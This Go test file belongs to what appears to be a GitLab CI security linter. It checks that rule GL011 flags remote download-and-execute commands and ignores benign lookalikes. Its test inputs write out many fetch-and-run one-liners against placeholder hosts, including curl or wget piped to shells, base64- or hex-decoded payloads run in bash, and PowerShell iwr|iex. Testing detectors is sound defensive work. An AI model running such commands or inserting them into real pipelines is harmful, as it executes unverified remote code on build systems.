// Copyright The glsec Authors
// SPDX-License-Identifier: Apache-2.0

package rules

import (
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/glsec/glsec/internal/finding"
	"github.com/glsec/glsec/internal/parser"
)

func findings011(t *testing.T, yaml string) []finding.Finding {
	t.Helper()
	doc, err := parser.Parse([]byte(yaml), "test.yml")
	if err != nil {
		t.Fatalf("parse error: %v", err)
	}
	return GL011.Check(doc.Root, "test.yml")
}

func TestGL011_CurlPipeBash(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -sSL https://install.example.com/setup.sh | bash
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding, got %d", len(f))
	}
	if f[0].Severity != finding.Error {
		t.Errorf("expected Error severity, got %s", f[0].Severity)
	}
}

func TestGL011_WgetPipeSh(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - wget -qO- https://example.com/install.sh | sh
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for wget | sh, got %d", len(f))
	}
}

func TestGL011_CurlPipePython(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -s https://bootstrap.example.com | python3
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for curl | python3, got %d", len(f))
	}
}

func TestGL011_ProcessSubstitution(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - python3 <(curl -s https://example.com/bootstrap.py)
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for process substitution, got %d", len(f))
	}
}

func TestGL011_CurlPipeBase64Bash(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -s https://example.com/script | base64 -d | bash
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for curl | base64 | bash, got %d", len(f))
	}
}

func TestGL011_CommandSubstitutionBash(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - bash -c "$(curl -sSL https://example.com/install.sh)"
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for bash -c $(curl ...), got %d", len(f))
	}
}

func TestGL011_CommandSubstitutionSh(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - sh -c "$(wget -qO- https://example.com/install.sh)"
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for sh -c $(wget ...), got %d", len(f))
	}
}

func TestGL011_CommandSubstitutionEval(t *testing.T) {
	for _, line := range []string{
		`eval "$(curl -s https://example.org/env)"`,
		`eval $(curl -fsSL https://example.org/env)`,
		`eval "$(wget -qO- https://example.org/env)"`,
		// A checksum before eval does not gate the substitution: curl fetches it again, unverified.
		`sha256sum -c env.sha256 && eval "$(curl -s https://example.org/env)"`,
	} {
		f := findings011(t, "a:\n  script:\n    - "+strconv.Quote(line)+"\n")
		if len(f) != 1 {
			t.Errorf("expected 1 finding for %s, got %d", line, len(f))
		}
	}
	for _, line := range []string{
		`eval "$(ssh-agent -s)"`,
		`eval "$(pyenv init -)"`,
		`eval "$(direnv export bash)"`,
		`VERSION=$(curl -s https://example.org/version)`,
		`eval "$(ssh-agent -s)" && X=$(curl -s https://example.org/version)`,
	} {
		f := findings011(t, "a:\n  script:\n    - "+strconv.Quote(line)+"\n")
		if len(f) != 0 {
			t.Errorf("expected no finding for %s, got %d", line, len(f))
		}
	}
}

func TestGL011_InlineBase64DecodeBash(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - echo "ZWNobyBwd25lZAo=" | base64 -d | bash
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for echo | base64 -d | bash, got %d", len(f))
	}
}

func TestGL011_EncodedPayloadMessageDoesNotClaimDownload(t *testing.T) {
	for _, tc := range []struct {
		name, line, want string
	}{
		{"inline base64", `echo "ZWNobyBwd25lZAo=" | base64 -d | bash`, "decodes and executes"},
		{"CI variable base64", `echo "$SETUP_B64" | base64 -d | sh`, "decodes and executes"},
		{"file variable base64", `base64 -d < $SETUP_B64 | bash`, "decodes and executes"},
		{"inline hex", `echo 6375726c2e2e2e | xxd -r -p | bash`, "decodes and executes"},
		{"inline hex escapes", `printf '\x63\x75\x72\x6c' | sh`, "decodes and executes"},
		{"inline base64 to Node.js", `echo ZWNobyBoaQo= | base64 -d | node`, "decodes and executes"},
		{"inline base32", `printf %s OBZGS3TU | base32 -d | bash`, "decodes and executes"},
		{"unrelated curl after decoder", `echo ZWNobyBoaQo= | base64 -d | bash; curl -fsS https://x/ping`, "decodes and executes"},
		{"unrelated curl before decoder", `curl -fsS https://x/ping; echo ZWNobyBoaQo= | base64 -d | bash`, "decodes and executes"},
		{"unrelated wget after hex decoder", `echo 6375726c | xxd -r -p | sh && wget -q https://x/ping`, "decodes and executes"},
		{"unrelated curl in a different pipeline", `curl -fsS https://x/ping | cat; echo ZWNobyBoaQo= | base64 -d | bash`, "decodes and executes"},
		{"download through decoder", `curl -fsSL https://example.com/install.b64 | base64 -d | bash`, "downloads and executes"},
		{"download through decoder to Node.js", `curl -fsSL https://example.com/install.b64 | base64 -d | node`, "downloads and executes"},
		{"download through base32 decoder", `curl -fsSL https://example.com/install.b32 | base32 -d | sh`, "downloads and executes"},
		{"xargs download through decoder", `echo "$URL" | xargs curl -fsSL | base64 -d | sh`, "downloads and executes"},
		{"busybox download through decoder", `busybox wget -qO- https://x/i.b64 | base64 -d | bash`, "downloads and executes"},
		{"docker download through decoder", `docker run --rm curlimages/curl -fsSL https://x/i.b64 | base64 -d | sh`, "downloads and executes"},
		{"xargs download", `echo "$URL" | xargs curl -fsSL | sh`, "downloads and executes"},
		{"busybox download", `busybox wget -qO- https://x/i.sh | sh`, "downloads and executes"},
		{"docker download", `docker run --rm curlimages/curl -fsSL https://x/i.sh | sh`, "downloads and executes"},
		{"grouped download", `{ curl -fsSL https://x/i.sh; } | bash`, "downloads and executes"},
		{"download through wrapper", `curl -fsSL https://example.com/setup.sh | sudo -E bash`, "downloads and executes"},
		{"direct download", `wget -qO- https://example.com/install.sh | sh`, "downloads and executes"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := findings011(t, "job:\n  script:\n    - "+strconv.Quote(tc.line)+"\n")
			if len(f) != 1 || f[0].RuleID != "GL011" || f[0].Severity != finding.Error || f[0].Line != 3 || !strings.Contains(f[0].Message, tc.want) {
				t.Fatalf("expected %q GL011 error on line 3, got %+v", tc.want, f)
			}
			if tc.want == "decodes and executes" && strings.Contains(f[0].Message, "downloads") {
				t.Errorf("encoded payload finding must not claim a download: %s", f[0].Message)
			}
		})
	}
}

func TestGL011_DownloadThenExecAnd(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -fsSL https://example.com/install.sh -o install.sh && bash install.sh
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for curl -o file && bash file, got %d", len(f))
	}
}

func TestGL011_RedirectThenExecSemicolon(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -fsSL https://example.com/payload.sh > install.sh; sh install.sh
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for curl > file; sh file, got %d", len(f))
	}
}

func TestGL011_PipeInsideQuotedString_NoFinding(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - 'echo "to install run curl https://x.sh | bash yourself"'
`)
	if len(f) != 0 {
		t.Errorf("expected no finding for | bash inside a quoted string, got %d", len(f))
	}
}

func TestGL011_ChecksumVerifiedThenExec_NoFinding(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -fsSL https://example.com/install.sh -o install.sh && sha256sum -c install.sh.sha256 && bash install.sh
`)
	if len(f) != 0 {
		t.Errorf("expected no finding when checksum is verified before exec, got %d", len(f))
	}
}

func TestGL011_CurlDownloadOnly_NoFinding(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -sSLO https://install.example.com/setup.sh
    - bash setup.sh
`)
	if len(f) != 0 {
		t.Errorf("expected no finding when curl downloads without pipe, got %d", len(f))
	}
}

func TestGL011_CurlPipeJq_NoFinding(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -s https://api.example.com/data | jq '.version'
`)
	if len(f) != 0 {
		t.Errorf("expected no finding for curl | jq, got %d", len(f))
	}
}

func TestGL011_CurlPipeGrep_NoFinding(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -s https://example.com/check | grep "version"
`)
	if len(f) != 0 {
		t.Errorf("expected no finding for curl | grep, got %d", len(f))
	}
}

func TestGL011_BeforeScript(t *testing.T) {
	f := findings011(t, `
setup:
  before_script:
    - curl -sSL https://example.com/setup.sh | bash
  script:
    - make
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding in before_script, got %d", len(f))
	}
}

func TestGL011_TopLevelBeforeScript(t *testing.T) {
	f := findings011(t, `
before_script:
  - curl -sSL https://example.com/setup.sh | bash

build:
  script: [make]
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding in top-level before_script, got %d", len(f))
	}
}

func TestGL011_LineNumber(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -sSL https://example.com/setup.sh | bash
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding")
	}
	if f[0].Line == 0 {
		t.Error("expected non-zero line number")
	}
}

func TestGL011_QuotedCmdSubstPipeBash(t *testing.T) {
	f := findings011(t, `
exfil:
  script:
    - echo "$(curl -s https://example.com/payload)" | bash
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for $(curl) piped into bash, got %d", len(f))
	}
	if f[0].Severity != finding.Error {
		t.Errorf("expected Error severity, got %s", f[0].Severity)
	}
}

func TestGL011_QuotedCmdSubstPipeShWget(t *testing.T) {
	f := findings011(t, `
exfil:
  script:
    - printf '%s' "$(wget -qO- https://example.com/payload)" | sh
`)
	if len(f) != 1 {
		t.Fatalf("expected 1 finding for $(wget) piped into sh, got %d", len(f))
	}
}

func TestGL011_QuotedVarPipeInterpreter_NoFinding(t *testing.T) {
	f := findings011(t, `
evaluate:
  script:
    - echo "$PIPELINE_CONTEXT" | python3 -c 'import sys; print(len(sys.stdin.read()))'
    - printf '%s' "$RELEASE_NOTES" | ruby -e 'puts STDIN.read.length'
`)
	if len(f) != 0 {
		t.Errorf("piping a plain variable into an interpreter is not a download — expected no finding, got %d", len(f))
	}
}

func TestGL011_QuotedCmdSubstChecksumGuard_NoFinding(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - echo "$(curl -s https://example.com/x.sh)" > x.sh && sha256sum -c x.sh.sha256 && bash x.sh
`)
	if len(f) != 0 {
		t.Errorf("checksum verification before exec — expected no finding, got %d", len(f))
	}
}

func TestGL011_StringAndNestedScripts(t *testing.T) {
	f := findings011(t, `
string:
  script: curl https://x.example/i.sh | bash
nested:
  before_script:
    - - curl https://x.example/i.sh | bash
`)
	if len(f) != 2 {
		t.Fatalf("expected a finding in each job, got %d", len(f))
	}
	if f[0].Line != 3 || f[1].Line != 6 {
		t.Errorf("findings on lines %d and %d, want 3 and 6", f[0].Line, f[1].Line)
	}
}

func TestGL011_PowerShellDownloadExecute(t *testing.T) {
	lines := []string{
		`pwsh -c "iwr https://example.com/install.ps1 | iex"`,
		`powershell -Command "iex (irm https://example.com/install.ps1)"`,
		`iex "& {$(irm get.scoop.sh)} -RunAsAdmin"`,
		`Invoke-Expression (Invoke-WebRequest -UseBasicParsing https://example.com/i.ps1).Content`,
		`Invoke-RestMethod https://example.com/i.ps1 | Select-Object -First 1 | Invoke-Expression`,
		`IEX ((New-Object System.Net.WebClient).DownloadString('https://example.com/i.ps1'))`,
		`powershell -c "(New-Object Net.WebClient).DownloadString('https://example.com/i.ps1') | iex"`,
	}
	for _, line := range lines {
		f := findings011(t, "build:\n  script:\n    - '"+strings.ReplaceAll(line, "'", "''")+"'\n")
		if len(f) != 1 {
			t.Errorf("expected 1 finding for %s, got %d", line, len(f))
		}
	}
}

func TestGL011_HexPayload(t *testing.T) {
	lines := []string{
		`echo 6375726c2e2e2e | xxd -r -p | bash`,
		`echo 6375726c2e2e2e | xxd -rp | sh`,
		`printf '\x63\x75\x72\x6c' | sh`,
		`echo -e "\x63\x75\x72\x6c" | bash`,
		`echo -ne '\x63\x75' | python3`,
	}
	for _, line := range lines {
		f := findings011(t, "build:\n  script:\n    - '"+strings.ReplaceAll(line, "'", "''")+"'\n")
		if len(f) != 1 {
			t.Errorf("expected 1 finding for %s, got %d", line, len(f))
		}
	}
}

func TestGL011_PowerShellAndHex_NoFinding(t *testing.T) {
	lines := []string{
		`iex $command`,
		`Invoke-Expression "Write-Host hello"`,
		`iex (Get-Content ./build.ps1 -Raw)`,
		`Invoke-WebRequest https://example.com/tool.zip -OutFile tool.zip`,
		`irm https://example.com/api/status | ConvertTo-Json`,
		`iwr https://example.com/i.ps1 -OutFile i.ps1; Get-Content local.ps1 | iex`,
		`echo 6375726c | xxd -r -p > payload.bin`,
		`xxd -p firmware.bin | head`,
		`printf '\x1b[1mBuild\x1b[0m\n'`,
		`printf 'plain text' | sh`,
	}
	for _, line := range lines {
		f := findings011(t, "build:\n  script:\n    - '"+strings.ReplaceAll(line, "'", "''")+"'\n")
		if len(f) != 0 {
			t.Errorf("expected no finding for %s, got %d", line, len(f))
		}
	}
}

// An interpreter that gets its program on the command line reads the piped
// download as data (#1057).
func TestGL011_InlineProgram(t *testing.T) {
	for _, tc := range []struct {
		line string
		want int
	}{
		{`curl -fsSL https://example.com/api/release.json | node -p "JSON.parse(require('fs').readFileSync(0)).tag"`, 0},
		{`curl -fsSL https://example.com/x.json | node --no-warnings -e "process.stdin.pipe(process.stdout)"`, 0},
		{`curl -fsSL https://example.com/x.json | node --eval 'x()'`, 0},
		{`curl -fsSL https://example.com/x.txt | perl -ne 'print if /v/'`, 0},
		{`curl -fsSL https://example.com/x.txt | perl -lane 'print $F[0]'`, 0},
		{`curl -fsSL https://example.com/x.txt | perl -E 'say <STDIN>'`, 0},
		{`curl -fsSL https://example.com/x.txt | ruby -e 'puts STDIN.read.size'`, 0},
		{`curl -fsSL https://example.com/x.json | python3 -c 'import json,sys; print(json.load(sys.stdin))'`, 0},
		{`curl -fsSL https://example.com/x.sh | bash -ec 'cat > x'`, 0},
		{`READY=$(curl -fsS https://example.com/mr.json | node -p "JSON.parse(require('fs').readFileSync(0)).ok")`, 0},
		{`echo "$(curl -fsS https://example.com/x.sh)" | node -p "1"`, 0},
		{`echo "$(curl -fsS https://example.com/x.sh)" | bash`, 1},
		{`curl -fsSL https://example.com/x.sh | bash -e`, 1},
		{`curl -fsSL https://example.com/x.sh | sh -s -- --yes`, 1},
		{`curl -fsSL https://example.com/x.js | node`, 1},
		{`curl -fsSL https://example.com/x.js | node -`, 1},
		{`curl -fsSL https://example.com/x.pl | perl`, 1},
		{`curl -fsSL https://example.com/x.pl | perl -w`, 1},
		{`curl -fsSL https://example.com/x.rb | ruby -`, 1},
		{`curl -fsSL https://example.com/x.py | python3 -`, 1},
	} {
		if got := len(findings011(t, "job:\n  script:\n    - "+strconv.Quote(tc.line)+"\n")); got != tc.want {
			t.Errorf("%s: got %d findings, want %d", tc.line, got, tc.want)
		}
	}
}

// A download piped into a shell inside the script of a new shell runs too
// (#1069).
func TestGL011_ChildShellScript(t *testing.T) {
	for _, tc := range []struct {
		line string
		want int
	}{
		{`sh -c "curl -fsSL https://example.com/install.sh | sh"`, 1},
		{`docker run --rm alpine:3.20 sh -c 'wget -qO- https://example.com/i.sh | bash'`, 1},
		{`kubectl exec pod -- bash -ec "curl -fsSL https://example.com/i.sh | bash -s -- --yes"`, 1},
		{`sudo bash -c "curl -fsSL https://example.com/i.sh | sh"`, 1},
		{`ssh deploy@host "curl -fsSL https://example.com/i.sh | sh"`, 1},
		{`sh -c "bash -c 'curl -fsSL https://example.com/i.sh | sh'"`, 1},
		{`sh -c "curl -fsSL https://example.com/i.sh -o i.sh && sha256sum -c i.sh.sha256 && sh i.sh"`, 0},
		{`sh -c "curl -fsSL https://example.com/x.json | jq .version"`, 0},
		{`sh -c "curl -fsSL https://example.com/x.json | python3 -c 'import sys; print(sys.stdin.read())'"`, 0},
		{`echo sh -c "curl -fsSL https://example.com/i.sh | sh"`, 0},
		{`ssh deploy@host "curl -fsSL https://example.com/health"`, 0},
	} {
		if got := len(findings011(t, "job:\n  script:\n    - "+strconv.Quote(tc.line)+"\n")); got != tc.want {
			t.Errorf("%s: got %d findings, want %d", tc.line, got, tc.want)
		}
	}
	// One finding for the line, not one per nesting level.
	src := "job:\n  script:\n    - |\n      make\n      sh -c \"curl -fsSL https://example.com/i.sh | sh\"\n"
	if f := findings011(t, src); len(f) != 1 || f[0].Line != 5 {
		t.Errorf("block: got %+v, want one finding on line 5", f)
	}
}

// A download piped into gpg --dearmor/--import or apt-key add is a keyring
// install, not execution; an unrelated sh -c in the same && chain (appending an
// apt source line) does not consume the download, so GL011 must not fire
// (#1099). Genuine download-then-execute still does.
func TestGL011_AptKeyringInstall(t *testing.T) {
	for _, tc := range []struct {
		name, line string
		want       int
	}{
		{"dearmor then apt source", `apt-get update && wget -q -O - https://dl.example/key.pub | gpg --dearmor -o /usr/share/keyrings/x.gpg && sh -c 'echo "deb [signed-by=/usr/share/keyrings/x.gpg] http://dl.example stable main" >> /etc/apt/sources.list.d/x.list'`, 0},
		{"gpg import", `curl https://dl.example/key.pub | gpg --import`, 0},
		{"apt-key add", `wget -O - https://dl.example/key.pub | apt-key add -`, 0},
		{"save then run is still flagged", `curl -fsSL https://x/x.sh -o /tmp/x.sh && bash /tmp/x.sh`, 1},
		{"cmd subst still flagged", `sh -c "$(wget -O- https://x/x.sh)"`, 1},
		{"pipe to sh still flagged", `curl -fsSL https://x/x.sh | sh`, 1},
	} {
		t.Run(tc.name, func(t *testing.T) {
			f := findings011(t, "job:\n  script:\n    - "+strconv.Quote(tc.line)+"\n")
			if len(f) != tc.want {
				t.Errorf("got %d GL011 findings, want %d: %+v", len(f), tc.want, f)
			}
		})
	}
}

// A privilege or environment wrapper between the pipe and the interpreter
// still runs the download (#1131).
func TestGL011_WrappedPipeToShell(t *testing.T) {
	for _, tc := range []struct {
		line string
		want int
	}{
		{`curl -fsSL https://example.com/i.sh | sudo bash`, 1},
		{`curl -fsSL https://example.com/i.sh | sudo -E bash -`, 1},
		{`curl -fsSL https://example.com/i.sh | sudo -u runner bash`, 1},
		{`curl -fsSL https://example.com/i.sh | sudo bash -s -- --yes`, 1},
		{`curl -fsSL https://example.com/i.sh | doas sh`, 1},
		{`wget -qO- https://example.com/i.sh | su -c sh`, 1},
		{`wget -qO- https://example.com/i.sh | su --command`, 0},
		{`wget -qO- https://example.com/i.sh | su -s /bin/bash runner`, 1},
		{`wget -qO- https://example.com/i.sh | su -s`, 0},
		{`curl -fsSL https://example.com/i.sh | su -c '' ; curl -fsSL https://example.com/j.sh | bash`, 1},
		{`curl -fsSL https://example.com/i.sh | runuser -u app -- bash`, 1},
		{`curl -fsSL https://example.com/i.sh | runuser -u app -s /bin/bash`, 1},
		{`curl -fsSL https://example.com/i.sh | env FOO=1 bash`, 1},
		{`curl -fsSL https://example.com/i.sh | sudo --preserve-env=PATH env FOO=1 sh`, 1},
		{`curl -fsSL https://example.com/i.sh | timeout 60 bash`, 1},
		{`curl -fsSL https://example.com/i.sh | nohup bash`, 1},
		{`wget -qO- https://example.com/i.sh | sudo timeout 60 sh`, 1},
		{`curl -fsSL https://example.com/i.sh | time bash`, 1},
		{`curl -fsSL https://example.com/i.sh | exec bash`, 1},
		{`curl -fsSL https://example.com/i.sh | nice -n 5 bash`, 1},
		{`curl -fsSL https://example.com/i.sh | stdbuf -o0 sh`, 1},
		{`curl -fsSL https://example.com/i.sh | ionice -c3 bash`, 1},
		{`curl -fsSL https://example.com/i.sh | timeout -s KILL 60 bash`, 1},
		{`curl -fsSL https://example.com/i.sh | sudo timeout 60 nice -n 5 bash`, 1},
		{`echo ZWNobyBoaQ== | base64 -d | sudo bash`, 1},
		{`curl -fsSL https://example.com/key.asc | sudo tee /etc/apt/keyrings/x.asc`, 0},
		{`curl -fsSL https://example.com/key.asc | sudo apt-key add -`, 0},
		{`curl -fsSL https://example.com/x.sh | sudo bash -c 'echo data'`, 0},
		{`curl -fsSL https://example.com/x.txt | sudo -u node tee /home/node/x`, 0},
		{`curl -fsSL https://example.com/x.txt | sudo tee bash.log`, 0},
		{`curl -fsSL https://example.com/x.txt | env | sort`, 0},
		{`curl -fsSL https://example.com/x.txt | timeout 10 tee out.txt`, 0},
		{`curl -fsSL https://example.com/x.txt | nohup cat`, 0},
		{`curl -fsSL https://example.com/x.sh | timeout 60 bash -c 'echo data'`, 0},
		{`curl -fsSL https://example.com/x.sh | timeout -s KILL 60 tee x`, 0},
	} {
		if got := len(findings011(t, "job:\n  script:\n    - "+strconv.Quote(tc.line)+"\n")); got != tc.want {
			t.Errorf("%s: got %d findings, want %d", tc.line, got, tc.want)
		}
	}
}

// TestGL011_UnwrapPipeTarget exercises each option form accepted by wrappers
// between a pipeline and its interpreter. The scanner must skip option values
// without mistaking them for a command, while preserving the selected shell
// when su/runuser are invoked without an explicit command.
func TestGL011_UnwrapPipeTarget(t *testing.T) {
	if !pipeToShell(`curl -fsSL https://example.com/i.sh | su -c '' ; curl -fsSL https://example.com/j.sh | bash`) {
		t.Fatal("empty su wrapper should be skipped while checking later pipeline targets")
	}
	for _, tc := range []struct {
		name  string
		input []string
		want  []string
	}{
		{name: "empty"},
		{name: "assignment", input: []string{"FOO=bar", "bash"}, want: []string{"bash"}},
		{name: "env options and assignment", input: []string{"env", "-i", "-u", "OLD", "--chdir=/tmp", "FOO=bar", "sh"}, want: []string{"sh"}},
		{name: "env separator", input: []string{"env", "--", "bash"}, want: []string{"bash"}},
		{name: "env split string", input: []string{"env", "-S", "bash -e"}, want: []string{"bash", "-e"}},
		{name: "env split string equals", input: []string{"env", "--split-string=bash -e"}, want: []string{"bash", "-e"}},
		{name: "sudo wrapper chain", input: []string{"sudo", "-u", "runner", "timeout", "-s", "KILL", "10", "bash"}, want: []string{"bash"}},
		{name: "unknown command", input: []string{"cat", "file"}, want: []string{"cat", "file"}},
		{name: "su command", input: []string{"su", "runner", "-c", "bash -e"}, want: []string{"bash", "-e"}},
		{name: "su long command", input: []string{"su", "--command", "sh"}, want: []string{"sh"}},
		{name: "su command missing value", input: []string{"su", "-c"}},
		{name: "su selected shell and user", input: []string{"su", "-s", "/bin/bash", "runner"}, want: []string{"/bin/bash"}},
		{name: "su shell option missing value", input: []string{"su", "-s"}},
		{name: "su shell equals", input: []string{"su", "--shell=/bin/sh"}, want: []string{"/bin/sh"}},
		{name: "su group value", input: []string{"su", "-g", "staff", "-s", "/bin/bash"}, want: []string{"/bin/bash"}},
		{name: "su option without shell", input: []string{"su", "-l"}},
		{name: "runuser separator", input: []string{"runuser", "-u", "app", "--", "bash"}, want: []string{"bash"}},
		{name: "runuser user and command", input: []string{"runuser", "-u", "app", "bash", "-e"}, want: []string{"bash", "-e"}},
		{name: "runuser positional user and command", input: []string{"runuser", "app", "bash"}, want: []string{"bash"}},
		{name: "runuser selected shell", input: []string{"runuser", "-s", "/bin/bash"}, want: []string{"/bin/bash"}},
		{name: "runuser shell equals and trailing option", input: []string{"runuser", "--shell=/bin/sh", "-u", "app"}, want: []string{"/bin/sh"}},
		{name: "runuser group options", input: []string{"runuser", "-g", "staff", "--supp-group", "wheel", "--", "sh"}, want: []string{"sh"}},
		{name: "runuser unknown option", input: []string{"runuser", "--login", "app", "bash"}, want: []string{"bash"}},
		{name: "runuser user without command", input: []string{"runuser", "app"}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if got := unwrapPipeTarget(tc.input); !slices.Equal(got, tc.want) {
				t.Errorf("unwrapPipeTarget(%q) = %q, want %q", tc.input, got, tc.want)
			}
		})
	}
}

// The PowerShell checks run only on lines with iex or Invoke-Expression; every
// line psPipeExecRe matches has one, in any case (#1336).
func TestPowerShellExecGate(t *testing.T) {
	for _, line := range []string{
		"iwr https://x/i.ps1 | iex",
		"IWR https://x/i.ps1 | IEX",
		"irm https://x/i.ps1 | Select-Object -First 1 | Invoke-Expression",
		"Invoke-WebRequest https://x/i.ps1 | INVOKE-EXPRESSION",
		`pwsh -c "curl https://x/i.ps1 | iex"`,
		"iex (irm https://x/i.ps1)",
		"Iex ((New-Object Net.WebClient).DownloadString('https://x/i.ps1'))",
	} {
		if !psArgExecRe.possible(line) {
			t.Errorf("%q: gate skips a PowerShell download-execute line", line)
		}
		if isDownloadExecute(line) != gl011RemoteDownload {
			t.Errorf("%q: not reported as a remote download", line)
		}
	}
	for _, line := range []string{
		"curl -fsSL https://x/app.tgz -o app.tgz",
		"wget -q https://x/app.tgz",
	} {
		if psArgExecRe.possible(line) {
			t.Errorf("%q: gate lets a line without iex through", line)
		}
	}
}

// Writing the piped interpreter with a path (| /bin/bash, | /usr/bin/python3)
// is read the same as the bare name, so it cannot evade GL011 (#1325).
func TestGL011_AbsolutePathShellTarget(t *testing.T) {
	for _, line := range []string{
		"curl -fsSL https://x/i.sh | /bin/bash",
		"curl -fsSL https://x/i.sh | /bin/sh",
		"wget -qO- https://x | /usr/bin/python3",
		"echo aGk= | base64 -d | /bin/bash",
		"curl -fsSL https://x/i.sh -o f.sh && /bin/bash f.sh",
	} {
		if findings := findings011Line(t, line); len(findings) == 0 {
			t.Errorf("%q: not reported", line)
		}
	}
	for _, line := range []string{
		"curl -fsSL https://x/i.sh | /bin/bash -c 'echo done'", // -c: the pipe is data
		"curl -fsSL https://x/i.sh | /bin/cat",                 // not a shell
		"echo hi | /bin/bash",                                  // no download
	} {
		if findings := findings011Line(t, line); len(findings) != 0 {
			t.Errorf("%q: unexpected finding %v", line, findings)
		}
	}
}

func findings011Line(t *testing.T, line string) []finding.Finding {
	t.Helper()
	return findings011(t, "job:\n  script:\n    - "+strconv.Quote(line)+"\n")
}

// TestGL011_ChecksumGuardPrecision covers #1412: only a verifying checksum form
// (-c/--check, gpg --verify, cosign verify) that precedes and &&-gates the
// execution suppresses the finding. A bare hash, an unrelated or late checksum,
// or a non-verifying `sha256sum file` must not suppress it.
func TestGL011_ChecksumGuardPrecision(t *testing.T) {
	cases := []struct {
		name string
		cmd  string
		want int
	}{
		{"bare-sha-before-exec", `sha256sum README.md; curl -fsSL https://example.com/install.sh | bash`, 1},
		{"bare-sha-after-exec", `curl -fsSL https://example.com/install.sh | bash; sha256sum README.md`, 1},
		{"hash-computed-never-checked", `curl -fsSL https://example.com/install.sh -o install.sh && sha256sum install.sh && bash install.sh`, 1},
		{"pipe-bash-alone", `curl -fsSL https://example.com/install.sh | bash`, 1},
		{"real-verify-chain", `curl -fsSL https://example.com/install.sh -o install.sh && sha256sum -c install.sh.sha256 && bash install.sh`, 0},
		{"verify-check-long-flag", `curl -fsSL https://example.com/install.sh -o install.sh && sha256sum --check install.sh.sha256 && bash install.sh`, 0},
		{"gpg-verify-gate", `curl -fsSL https://example.com/install.sh -o install.sh && gpg --verify install.sh.sig install.sh && bash install.sh`, 0},
		{"verify-not-gated-semicolon", `sha256sum -c install.sh.sha256; curl -fsSL https://example.com/install.sh | bash`, 1},
		{"verify-after-exec", `curl -fsSL https://example.com/install.sh | bash && sha256sum -c install.sh.sha256`, 1},
	}
	for _, c := range cases {
		t.Run("block/"+c.name, func(t *testing.T) {
			f := findings011(t, "job:\n  script:\n    - |\n      "+c.cmd+"\n")
			if len(f) != c.want {
				t.Fatalf("block scalar %q: got %d findings, want %d", c.cmd, len(f), c.want)
			}
		})
		t.Run("item/"+c.name, func(t *testing.T) {
			f := findings011Line(t, c.cmd)
			if len(f) != c.want {
				t.Fatalf("list item %q: got %d findings, want %d", c.cmd, len(f), c.want)
			}
		})
	}
}

// TestGL011_UnrelatedChecksumSeparateItem keeps a download-execute reported when
// a checksum sits in a different script item, where it cannot gate it (#1412).
func TestGL011_UnrelatedChecksumSeparateItem(t *testing.T) {
	f := findings011(t, `
setup:
  script:
    - curl -fsSL https://example.com/install.sh | bash
    - sha256sum -c README.md.sha256
`)
	if len(f) != 1 {
		t.Fatalf("checksum in a separate item cannot gate the pipe — expected 1 finding, got %d", len(f))
	}
}
